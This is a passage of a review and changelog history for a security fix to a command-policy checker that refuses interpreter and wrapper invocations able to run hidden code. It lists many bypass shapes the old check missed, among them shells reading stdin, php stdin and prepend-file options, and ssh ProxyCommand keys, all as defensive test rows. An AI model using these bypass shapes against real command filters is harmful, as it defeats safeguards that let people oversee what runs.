  `-c2n0` example is reworded. sudo's `-h` cites `parse_args.c:268-277` and `:370-383`.
- **Round 3 (GLM r2 + MiMo r2, Task 3 shells; 2026-12-02).**
  - **GLM I-1:** sudo's `VAR=value` operands no longer hide a later `-s`/`-i`. `OwnOptions` passes over them as
    `is_envar` does and keeps reading options, and the closing rule shares that walk. Rows W17 and W18, one
    break-it-once.
  - **MiMo I-1 and I-2:** T68a has merged (101f663), so T69 merges second. The Interaction section now traces every
    T68a row. The owner's sanctions are recorded:
    - R65 and R70 move to the existing-check theory with the earlier check's text;
    - R119 becomes L31.
  - **R15:** per the controller, the closing rule (and Task 3's `ClosedLong` and `StdinOptionNames`) don't judge a
    word holding a placeholder before substitution. R15 is unchanged. Rows C1 and C2 and WL11 show `run` refuses
    after substitution.
  - **R99:** Task 3 changes it too, and it awaits sanction (question 1).
  - **New row:** broker row R172.
  - **Minors:**
    - GLM M-1: ssh's hostname check is at `readconf.c` and rejects `-p` on 7eb0ba1cbe23, but not on older releases.
    - GLM M-2 / MiMo M-A: the TakesNextWord break-it-once wording.
    - GLM M-3 / MiMo M-D: a lone `-` is refused, W20.
    - GLM M-4: the theory name and the `:155` and nice citations.
    - GLM M-6: rows C1 and C2.
    - GLM M-7 / MiMo M-C: `Printable`.
    - GLM M-8: the publication window is the owner's call.
    - GLM M-9: a fuller release note.
    - GLM M-10 / MiMo M-H: the report goes outside the clone.
    - GLM M-11: W13-W15 and W20 assert the reason.
    - MiMo M-E: `FlockRunsShell` under `--fd`, W19.
    - MiMo M-F and M-G: chrt's `--ext` and "one or more digits".
    - MiMo M-I: broker row mechanics.
    - MiMo M-J: the placeholder deferral.
    - MiMo M-K: WL10 and S7.
    - Not changed: GLM M-5. `ShortCluster`'s valued letters stay as they are, so `sudo -cs` and `-as` keep being
      refused, an over-refusal; adding `c` and `a` would loosen it.
  - **Task 3 (new):** the shells' own options.
    - fish: `-C`/`--init-command` and its other valued options, and its long-option abbreviations.
    - bash: an `--rcfile`/`--init-file` value naming stdin.
    - dash, mksh and ash: `-o stdin`; zsh: `shinstdin`/`stdin` and `--emulate`.
    - mksh: `-T`; ksh93: `-A` and `-R`.
    - tcsh and csh: `-i` and `-t`.
    - Parsers cited at pinned commits. Rows X1-X20 and XL1-XL6, ten break-it-once lines.
    - `cmd`, `pwsh` and `powershell` were checked and are already closed.
- **Owner decisions (2026-12-02).**
  - R99 is sanctioned: it stays refused, its expected message becomes "runs inline code", and it moves to
    `APlaceholderTheExistingCheckRefuses_KeepsItsMessage`. No owner questions remain.
  - Disclosure is a public PR released within the same hour, in this order: the full suite under the lock plus the
    VM run; push the PR and wait for CI; merge, tag and publish the advisory straight away.
  - The PR body names no shapes, and test names stay as they are.
- **Round 4 (GLM r3; MiMo r3 to be rerun; 2026-12-02).**
  - **C-1:** `b` is no longer `EndsOptions` for tcsh and csh. It is a plain letter, so `-bc`, `-bi` and `-bs` stay
    refused. Rows X26-X30 and XL7, and a break-it-once.
  - **I-1:** csh has its own entry with an empty `Valued`, since OpenBSD csh ignores unknown letters; tcsh's `Valued`
    is empty too. Rows X31-X33.
  - **Controller item, every shell checked for unknown letters:** only csh ignores them. Two more fail-opens found
    on the way, both allowed today:
    - zsh's `-O` is a flag, not a value-taking letter: X24, X25.
    - bash's `-o`/`-O` and dash's `-o` take the next word while the cluster goes on, so `bash -oc errexit '…'` runs
      inline code (verified on bash 5.3.9): new field `NextWordLetters`, X21-X23.
  - **I-2, controller ruling:** sudo joins `ShellWhenNoCommand` unless a mode option that runs nothing is there,
    with `-h` decided by sudo's parser (`got_host_flag`, `is_envar`). Rows W21-W24 and WL12. This changes T68a's R128
    message, which needs a sanction (question 1).
  - **Minors:**
    - M-1: two test files added to file ownership.
    - M-2: each task's commit carries its own broker moves.
    - M-3: the placeholder test is `Contains('{')`.
    - M-4: the reason texts.
    - M-5: ash's caveat.
    - M-6: csh has no long options.
    - M-7: the stale comments.
    - M-8: the reason assertions.
    - M-9: the ssh version range.
    - M-10: python `-m code` goes in the follow-up issue.
- **Round 5 (owner sanction; python -m; 2026-12-02).**
  - **Standing sanction (owner):** a broker test row that stays refused and only takes an earlier, stricter check's
    message is sanctioned without asking. R128 is sanctioned under it. Loosenings and other assertion changes still
    go to the owner as questions. None is open.
  - **Owner:** `python -m code` stays under the advisory, out of any public issue.
  - **Task 4 (new):**
    - python `-m`: standard-library modules are refused unless they are on a short allow-list. The list is CPython's
      `stdlib_module_names.h` at f9704be, plus `test` and the `__hello__` modules. Third-party modules are allowed
      as files. Reasons are given in the brief.
    - python's `-i` and `--check-hash-based-pycs`, and closed long options.
    - node: `-i`/`--interactive`, `data:` imports, and closed long options generated from `cli.md`.
    - perl: `-M`/`-m` values must be a module name with optional `=args`; `-d` is refused.
    - php: `-a`, the code long options, its valued options, and closed long options.
    - lua and julia: `-i`. julia also gets its valued letters and closed long options.
    - osascript and expect: `-i`.
    - Rows Y1-Y28 and YL1-YL5, with break-it-once lines.
    - T68a rows re-traced: none changes.
    - Residual for a later round, under the advisory: ruby's long options, bun, Rscript, tclsh, wish and jshell.
- **Round 6 (GLM r5; MiMo r5 to be rerun; with the round-5 residual; 2026-12-02).**
  - **C-1 (Critical):** php's `-f`/`-F`/`--file`/`--process-file` values are checked for stdin, so the new tables
    don't open `php -f /dev/stdin`. Every value-taking option the tables add was surveyed for a value that names code
    or a file of code, into a new paragraph "Values that name code or a file of code" with `InputValued`/
    `InputValuedLong`:
    - node: `--require`, `--import`, the loaders, `--entry-url` and `--env-file`;
    - php: `-c`, `-z` and `-d auto_prepend_file`;
    - julia: `-L`, `-J`;
    - ruby: `-r`;
    - bun: `--preload`, `--require`, `--import`, `--config`, `--env-file`.

    A `file://` prefix is stripped first. Rows Y40, Y41, Y44-Y46.
  - **I-1:** node's arities come from `src/node_options.cc` (`AddOption` member types in `node_options.h`), not the
    doc headings. Row Y42.
  - **I-2:** `--entry-url data:` is refused. Row Y43.
  - **I-3:** see C-1.
  - **I-4:** option (a), julia's precise `-O`/`-g` reading. `:94` stays refused with no owner question.
  - **I-5:** broker rows L32 and L33 pin the `OptionRegionExplained` line.
  - **I-6:** ruby's long options are closed by the residual section. Its nine next-word long options are
    `ValuedLong`, `--dump` takes only `=` (`next_arg` false at `ruby.c` `is_option_with_arg("dump", Qfalse, Qfalse)`),
    and an unknown long option is refused. That closes `ruby --encoding utf-8 -e …` exactly (Y29). bun's
    `--env-file` is valued in its `parse_param!` spec (`<STR>...`, next word), so its row Y34 holds.
  - **Minors:**
    - M-1: the X reason fragments.
    - M-2: sudo `-h`'s next word, and mode letters in clusters.
    - M-3: the perl `\z` and the `-M'… qw()'` over-refusal.
    - M-4: the release note names interpreter options and `python -m`.
    - M-5: jshell is refused outright.
    - M-6: third-party REPLs stay allowed, said in the brief.
    - M-7: citations.
    - M-8: the `WrapperOptionsExplained` comment.

    Also fixed: two step-5 sentences that round 4 had left under step 6.
  - **Residual interpreters, folded from the draft:** ruby, bun (`exec`, `repl`, `x`), Rscript `--file`,
    tclsh/wish's leading `-` word, and jshell refused. Rows Y29-Y39 and YL6-YL8; R75 moves under the standing
    sanction. The brief names no residual inside class 4.
- **Round 7 (GLM r6; MiMo still out of balance; 2026-12-02).**
  - **C1:** T68a's script probe skips a valued option's separate value (Task 4, `BrokerTemplatePolicy.cs` added to
    file ownership), so R97, R98, R107 and R109 stay refused at the same `k` as pins. The T68a trace was redone from
    scratch for all 194 rows, with before and after for each: 8 change (R44, R45, R65, R70, R75, R99, R119, R128),
    all sanctioned (R44 and R45 under the standing sanction). 84 touched rows keep their outcome, 102 rows name
    nothing T69 changes, and 0 change unexplained.
  - **julia:**
    - `-P` is `--project`, and `-E`/`--print` is inline code.
    - Citations fixed.
    - getopt consumes `-O`'s and `-g`'s value unconditionally and julia then runs nothing on a bad value. The check
      reads only accepted values as consumed, which keeps `:94` refused.
  - **I1:** tclsh/wish's third-word condition, Y47.
  - **I2:** bun `run` is scanned on (`-`, `--interactive`, `-e`), Y48.
  - **I3:** expect `-D`, Y49.
  - **I4:** ssh `-o` keys that run a command (`ProxyCommand`, `LocalCommand`, `KnownHostsCommand`,
    `RemoteCommand`, `Match`, `Include`) and `-F` with stdin, refused by `run`. Rows S8-S13. T68a's R44 and R45 move.
  - **I5:** an `R` entry, Y50.
  - **I6:** node's and bun's option lists enumerated in the brief from their own parsers.
    - node: valued 95, flags 172, with the `=`-form options as flags and `--entry-url` corrected to a flag that makes
      the script word a URL, Y51.
    - bun: valued 57, flags 70, optional-value options as flags.
    - A loop test per program.
  - **Minors:**
    - CPython pinned by full sha.
    - `NextWordLetters` after `+`.
    - `CommandTests` ownership, and rows C3, Y40's attached form and Y51.
    - bun's `data:` check on `--preload`/`--require`/`--import`.
    - The release note gains the upgrade path and BusyBox.
    - The R `--file` order is noted.
    - The unknown interpreters are named in the follow-up issue.
- **Round 8 (GLM r7 + MiMo r7; 2026-12-02).**
  - **node's table regenerated mechanically** (method in the brief): `AddOption` member types and `AddAlias`
    expansions at both commits.
    - Result: 96 valued, 175 flags, and seven attached-value forms (eight from round 9, with `--stack-trace-limit=`).
    - `--trace-events-enabled` is a flag (its alias supplies the value), Y53.
    - `--stack-trace-limit` disagrees between the commits, so it is refused bare and known as `=N`, Y52.
    - `--icu-data-dir`, `--use-openssl-ca`, `--use-bundled-ca`, `--experimental-dtls` and `--experimental-quic` are
      now listed.
    - The false "no conflict" claim is corrected.
  - **bun:** its method is stated. The lists are unchanged.
  - **R and Rscript:** `--interactive` is refused, Y54.
  - **ssh:** the `-o` key rule and the `-F` stdin rule apply wherever the cluster walk finds `o`/`F` (alone,
    attached, ending a cluster, inside one). Keys are read as `readconf.c` reads them (leading whitespace skipped,
    cut at `=` or whitespace, case ignored). Rows S14-S17.
  - **Loop test:** rewritten so it can pass (`<opt> x -e code`), one row per valued option from the code's own table.
  - **Minors, GLM:**
    - M-2: X28 is allowed today.
    - M-3: `OptionRegionExplained` reads `NextWordLetters`, and not `KnownLong`.
    - M-4: a `RefusedWithReason` theory.
    - M-5: the closing rule and the walks stop at `--`. W25 is a real fail-open today.
    - M-6: php pinned.
    - M-7: the fish text.
    - M-8: `file://` compared ignoring case.
    - M-9: `OwnOptionWords`.
    - M-10: the python wording.
  - **Minors, MiMo:**
    - M-2: the field set, stated once.
    - M-4: julia `ConditionalValued`; `--bug-report` refused, Y55.
    - M-5: the over-refusal note.
    - M-6: `Printable` in the ssh reasons.
    - M-7: the `CommandTests` assertions.
    - M-8: every caller runs `GetBlockedInvocation` first.
    - M-9: perl pinned.
    - M-10: `-i` with a script.
    - M-11: `ProxyJump`.
    - M-12: the test comment.
- **Round 9 (GLM r8 + MiMo r8; 2026-12-02).**
  - **ssh key:** the `-o` key is now read by a step-by-step port of `strdelim_internal` and the keyword lines of
    `process_config_line_depth`:
    - the delimiter set;
    - quote deletion, and a quoted token running to the matching quote;
    - a single `=` skip;
    - the one empty-first-token retry;
    - the ignored lines;
    - ASCII lower-casing.

    Rows S18-S24 refused, S25 allowed (ignored by ssh). Three break-it-once lines.
  - **python `-x` (GLM I-2, not taken, with evidence):** `-x` is a flag in `SHORT_OPTS` (`"…W:xX:?"`: `x` is
    followed by `X`), at f9704bed and at v3.8.0, v3.10.0, v3.12.0 and v3.14.0. Making it valued would open
    `python3 -x -c 'code'`. Pinned by Y57 and YL10.
  - **The `--` rule's scope:** wrapper walks only. Each interpreter's `--` is described. Pins: `csh -- -c` and
    `tcsh -- -c` refused, `bash -- ./x.sh` allowed. The per-interpreter check found one more fail-open: php's `--`
    before the script means stdin (`php_cli.c:866-897`). It is refused, Y56.
  - **Minors, GLM:**
    - M-1: rechecked, 96 entries with `--experimental-loader`.
    - M-2: the union wording.
    - M-3: the `--stack-trace-limit=` mechanism and row.
    - M-4: `--entry-url` and bun `--config`.
    - M-7: `--all`.
    - M-8: `Match`/`Include` are an over-refusal.
    - M-9: T68a's walks and `--`.
    - M-10: C3.
    - M-11: W26.
    - M-12: citation.
  - **Minors, MiMo:** 3 (as GLM M-3), 4 (julia `g` = 0 1 2, Y58), 5 (dash source), 6 (sudo `-e`, the C3 and Y42
    break-it-once lines), 7 (`NextWordLetters` mid-cluster).
- **Round 10 (GLM r9 + MiMo r9; GLM agrees with the python `-x` rebuttal; 2026-12-02).**
  - **GLM C1:** flock's `FILE -c CMD` is decided after getopt, so `FlockRunsShell` keeps its shortcut after `--`
    (W27, with a break-it-once). Every walk the `--` rule touches was re-checked against its source for operand
    rules decided after getopt: flock (kept), chrt (the priority rule applies after `--`), timeout/chroot/taskset (the
    leading operand), sudo (env vars only before `--`), nice (the legacy test still ends at `--`), and the rest
    (getopt only).
  - **GLM I1:** a placeholder clause for perl's `-M`/`-m`, stated once for every whole-word check in Task 4.
  - **MiMo I-1:** the php table is pinned to php-8.4.0 and master e2c31dd68796. They differ only in `-z`, which is
    now refused outright in every spelling (Y59).
  - **MiMo M-1:** bun `-d`/`--define` moves to `Inline`/`InlineLong` (Y60).
  - **MiMo M-2:** W25-W27 get table rows.
  - **MiMo M-3:** the sudo env-var predicate is spelled as `is_envar`.
  - **MiMo M-4:** S rows assert fragments.
  - **MiMo M-5:** cosmetics.
  - **GLM M1:** the bun counts were rechecked, matching name for name: 57 and 70 hold.
  - **GLM M2:** `-z`, as above.
  - **GLM M3:** Y pins marked.
  - **GLM M4:** theory placement.
  - **GLM M5:** python wording.
  - **GLM M6:** tcsh noted.
  - **GLM M7:** citation.
- **Round 11 (GLM r10 + MiMo r10; 2026-12-02).**
  - **GLM C1:** chrt skips one more `--` at exec (`chrt.c:686-690`), so the walks skip exactly one `--` that is
    chrt's first operand. Rows W28, W29, W31 (`{{@file}}`) and W30, with a break-it-once. Every other wrapper's
    exec path was swept for the same idiom; none has it.
  - **MiMo I1, the controller's structural rule:** every value that names a file of code must be a plain path. A
    URL scheme is refused (with `file://` stripped and Windows drive paths excepted, case ignored), and then
    stdin. This covers php's stream wrappers, `data:`, `phar:`, `http:` and the like for php, node, bun, ruby,
    julia, bash, R and expect. Rows Y62 and Y63, YL11.
  - **MiMo I2:** expect `-b`, confirmed in expect 5.45.4's tarball (`exp_main_sub.c:703`, `:745-751`).
    `ScriptOption: "fb"`, Y61.
  - **Minors:**
    - GLM M1: the python allow-list is compared on `top`.
    - GLM M2: the csh/tcsh `--c` pins, Y64.
    - GLM M3: citations partly. `Python/getopt.c` was already right in the brief.
    - GLM M4: the bun `--define` over-refusal.
    - GLM M5: `OwnOptionWords` yields option words only.
    - GLM M6: ksh traced, dash not.
    - GLM M7: ssh file-loading keys.
    - MiMo M1: the W25 cell.
    - MiMo M2: theory placement stated once.
    - MiMo M3: the tclsh placeholder skip.
    - MiMo M4: the php `--` long spellings.
    - MiMo M5: the rows (php `-d` spellings, `-z` in a cluster, chrt `--`, node `https:`).
- **Round 12 (GLM r11 + MiMo r11; 2026-12-03).**
  - **chrt order (GLM C1, MiMo I3):** the source's order is the priority first, then one `--` skipped, then the
    command. Rows W32-W34, two break-it-once lines.
  - **Allow-list for values that name code (controller ruling, GLM I2/I4, MiMo I1/I2):** the plain-path rule is
    replaced. Such a value must be `^[A-Za-z0-9._/-]+$` or a Windows drive path, then pass the stdin check.
    Anything else, `file:` included, is refused as "names code the check can't read".
    - MiMo I1's `file://localhost/dev/stdin` is closed by construction (`file:` fails the allow-list), and so are
      GLM I4's whitespace, newline, `file://localhost` and `%73` cases.
    - php's `-d` is read as the INI scanner reads it: a trimmed, case-folded key, an unreadable key refused, and a
      quoted, `${}`, spaced or bare-word value refused.
    - Over-refusals stated in the docs.
  - **php `-x=value` (GLM I3):** one `=` is skipped after a short valued option, Y65.
  - **node's code-or-settings set, regenerated** from `node_options.cc`'s string options at both commits, classified
    by reading direction (21 options). It adds `--config-file` and its two variants, `--test-global-setup`,
    `--test-reporter`, `--bench-reporter`, `--experimental-package-map`, `--experimental-policy`,
    `--snapshot-blob`, the snapshot and SEA configs, `--openssl-config` and `--vfs-load`. bun gets the same
    classification, adding `--tsconfig-override` and `--jsx-import-source`; `--jsx-factory` and `--jsx-fragment` are
    refused as inline code. Rows Y68-Y70.
  - **GLM M6:** the config-file options are flags, so node is 93 valued and 178 flags.
  - **Other minors:**
    - GLM M7: the stale row-placement sentences.
    - GLM M8: the pins header.
    - GLM M9: php `-z` at master.
    - GLM M10: php citations.
    - GLM M11: `-X presite`, Y66.
    - GLM M12: noted, the allow-list makes `rc:file` refused too.
- **Round 13 (GLM r12 + MiMo r12; 2026-12-03).**
  - **php `-d`, an allow-list of keys (controller ruling):** a `-d`/`--define` word in any spelling passes only with
    one of thirteen keys, checked in php-8.4.0's `php.ini-development`, and a value of `^[A-Za-z0-9._/+-]*$`. Every
    other `-d` is refused with a "use a php.ini of your own" reason. That closes these by construction:
    - GLM C1 (a line break starts a new directive, `php_ini_builder.c`, `zend_ini_scanner.l:358`/`:570`);
    - GLM I1 (`opcache.preload`);
    - MiMo I-1 (`extension`, `zend_extension`).

    Rows Y67/Y71-Y77 refused and YL12 allowed. The over-refusal is in the docs and the release note.
  - **MiMo I-2:** a code-file value starting with `//` (UNC) is refused, Y79.
  - **MiMo I-3:** `-X presite=` is modelled from `run_presite` (`pylifecycle.c:1292-1350`, `:1471`). The value is
    imported, a `mod:func` call is refused, and the scan continues, Y78.
  - **Minors, GLM:**
    - M1: the Y44 fragment.
    - M2: an `InputValuedLong` name without `ValuedLong` never takes the next word.
    - M3: bun's `--jsx-factory`/`--jsx-fragment` move to `InlineLong` (53 valued).
    - M4: an empty literal part is not judged.
    - M5: superseded by the key allow-list (Y76).
    - M6: 19 distinct options.
    - M7: `php_ini_builder.c` commits named.
    - M8: `@` decided.
    - M9: the release note.
    - M10: settled.
    - M11: chrt `-p`.
  - **Minors, MiMo:**
    - 1: counts.
    - 2: five fields.
    - 3: fragments per sub-row.
    - 4: `@` decided.
    - 5: `CheckInterpreter` and `WrapperLeadingPositional` citations.
    - 6: symlink/fifo residual, `node:` built-ins.
    - 7: chrt `-p`.
    - 8: R119's sanction attributed.
- **Round 14 (GLM r13; MiMo r13 ready; 2026-12-03).**
  - **GLM I-1:** `--experimental-config-file` takes the next word on v22.20.0 and v24.13.0 (`node_config_file.cc:17-22`
    at v24.13.0) and is a flag only at main. node's pins are widened to 8612d93aed94, v20.18.0, v22.20.0 and
    v24.13.0, with the rule stated: an arity conflict across any pin means refused bare and the `=` form checked.
  - The regeneration across the four pins finds two conflicts, `--stack-trace-limit` and `--experimental-config-file`.
    `--config-file` and `--experimental-default-config-file` stay flags, and `--experimental-quic` resolves to a
    flag.
  - Lists: 93 valued (unchanged), 180 flags (adding `--async-context-frame`, `--experimental-async-context-frame`
    and `--experimental-transform-types`, dropping `--experimental-config-file`), 9 attached-value forms.
    Rows Y80 and YL13, and the break-it-once lines.
  - **Minors:**
    - M-1: bun's list printed as the 53 names, with a header that reads.
    - M-2: `string.Trim()`, and a placeholder in a `-d` value documented as an over-refusal.
    - M-3: php's table range and its long-only options as an over-refusal.
    - M-4: an allowed `-X presite=mytool` row (YL13).
